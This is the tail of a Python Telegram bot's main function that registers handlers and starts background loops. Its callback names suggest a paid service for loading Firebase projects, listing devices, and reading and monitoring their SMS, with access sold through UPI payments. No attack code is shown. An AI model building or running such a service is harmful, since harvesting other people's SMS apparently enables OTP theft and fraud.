    print(f"  Captcha: {'ON' if captcha_enabled else 'OFF'}")
    print(f"  Referral: 1 refer = {get_referral_hours():g} hours")
    print(f"  Buy packages: {len(BUY_PACKAGES)}")
    print(f"  UPI: {(UPI_CONFIG.get('upi_id') or 'not set')}")
    print(f"  SMS Monitor idle timeout: {SMS_MONITOR_IDLE_TIMEOUT // 60} minutes")
    print("=" * 60)

    app = Application.builder().token(BOT_TOKEN).build()
    bot_instance = app.bot

    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CommandHandler("admin", admin_cmd))
    app.add_handler(CallbackQueryHandler(
        admin_callback,
        pattern=r"^admin_(back|stats|channels|add_channel|add_firebase|bulk_firebase|manage_fb|broadcast|toggle_maintenance|toggle_captcha|remove_channel:\d+|fb_refresh:\d+|fb_delete:\d+|fb_info:\d+|fb_clear_all|gift_access|gift_single|gift_all|packages|pkg_add|pkg_edit:.+|pkg_del:.+|pkg_info:.+|ref_hours|join_bonus|upi|upi_set|upi_remove|pay_approve:.+|pay_reject:.+)$"))
    app.add_handler(CallbackQueryHandler(generate_number_callback,
                                          pattern="^generate_number$"))
    app.add_handler(CallbackQueryHandler(
        buy_callback,
        pattern=r"^(buy_packages|buy_back|buy_select:.+|buy_submit:.+|noop_buy)$"))
    app.add_handler(CallbackQueryHandler(
        menu_callback,
        pattern=r"^(device_list|menu_back|dev:.+|sms_refresh:.+|sms:.+|smsmon:.+|smsmon_stop:.+|force_verify|scan_active|scan_fb:\d+|delete_fb:\d+|fbnoop:\d+|noop|devpage:\d+|manage_firebase)$"))
    app.add_handler(MessageHandler(
        filters.PHOTO & filters.ChatType.PRIVATE,
        payment_proof_photo))
    app.add_handler(MessageHandler(
        filters.TEXT & ~filters.COMMAND & filters.ChatType.PRIVATE,
        text_router))
    app.add_handler(ChatJoinRequestHandler(on_chat_join_request))
    app.add_error_handler(_telegram_error_handler)

    async def _post_init(application):
        global bot_instance, BOT_USERNAME
        bot_instance = application.bot
        try:
            me = await application.bot.get_me()
            BOT_USERNAME = me.username or "YourBot"
            logger.info("Bot username cached: @%s", BOT_USERNAME)
        except Exception as exc:
            logger.warning("could not cache bot username: %s", exc)
            BOT_USERNAME = "YourBot"
        application.bot_data["maintenance_task"] = asyncio.create_task(
            _maintenance_loop(application.bot))
        application.bot_data["device_refresh_task"] = asyncio.create_task(
            _global_device_refresh_loop())

    async def _post_stop_with_cleanup(application):
        task = application.bot_data.pop("maintenance_task", None)
        if task and not task.done():
            task.cancel()
            await asyncio.gather(task, return_exceptions=True)
        task = application.bot_data.pop("device_refresh_task", None)
        if task and not task.done():
            task.cancel()
            await asyncio.gather(task, return_exceptions=True)
        await _post_stop(application)

    app.post_init = _post_init
    app.post_shutdown = _post_stop_with_cleanup
    print("Bot running...")
    app.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=True)


if __name__ == "__main__":
    main()